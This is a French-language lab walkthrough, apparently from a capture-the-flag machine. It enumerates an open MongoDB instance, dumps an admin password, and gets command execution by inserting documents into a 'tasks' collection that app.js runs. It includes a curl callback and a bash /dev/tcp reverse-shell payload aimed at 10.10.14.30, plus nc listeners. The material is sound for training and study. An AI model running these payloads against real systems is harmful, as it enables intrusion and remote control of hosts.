---
icon: database
---

# MongoDB - 27017

### Mongo Database Enumeration

<figure><img src="../.gitbook/assets/image (2901).png" alt=""><figcaption></figcaption></figure>

Connexion à la base de données MongoDB (port 27017 ouvert) :

```bash
mongo
show dbs
use blog
show tables
db.users.find()
```

<figure><img src="../.gitbook/assets/{441FD16F-EA2F-475A-880B-885A5078D262}.png" alt="" width="563"><figcaption></figcaption></figure>

* user: admin
* password : IppsecSaysPleaseSubscribe

<figure><img src="../.gitbook/assets/{B0D869E1-98AD-45C8-A37A-0CD27A912A0D}.png" alt=""><figcaption></figcaption></figure>

### Mongo DB RCE

Le script `app.js` exécute des commandes système provenant des documents MongoDB (via `doc.cmd`). Cela présente une vulnérabilité critique, car des commandes arbitraires peuvent être injectées et exécutées.

<figure><img src="../.gitbook/assets/image (843).png" alt=""><figcaption></figcaption></figure>

Pour confirmer que nous pouvons exécuter des commandes via MongoDB

**Créer un serveur web local**

Sur la machine attaquante, lancez un serveur web pour observer les requêtes :

```bash
python3 -m http.server 80
```

**Insérer une commande de test dans la collection `tasks`**

Dans MongoDB, insérez une commande qui effectue une requête HTTP vers votre machine attaquante

```bash
db.tasks.insert({  cmd: "curl http://10.10.14.30"})
```

**Observer les requêtes**

Si vous voyez une requête dans les logs du serveur web, cela confirme que les commandes sont exécutées.

<figure><img src="../.gitbook/assets/image (844).png" alt=""><figcaption></figcaption></figure>

on lance un revrselll

on se met en ecoute port 443

```bash
nc -nlvp 443
```

#### Lancer un Reverse Shell

**Configurer un écouteur sur le port 443** Sur la machine attaquante :

```bash
nc -nlvp 443
```

**Insérer une commande de reverse shell**

Dans MongoDB, insérez une commande pour établir un reverse shell :

```bash
db.tasks.insert({  cmd: "bash -c 'bash -i >&/dev/tcp/10.10.14.30/443 0>&1'"})
```

**Connexion réussie** Une fois la commande exécutée, vous obtenez un shell interactif sur la machine cible sous l'utilisateur **tom**.

<figure><img src="../.gitbook/assets/image (845).png" alt=""><figcaption></figcaption></figure>
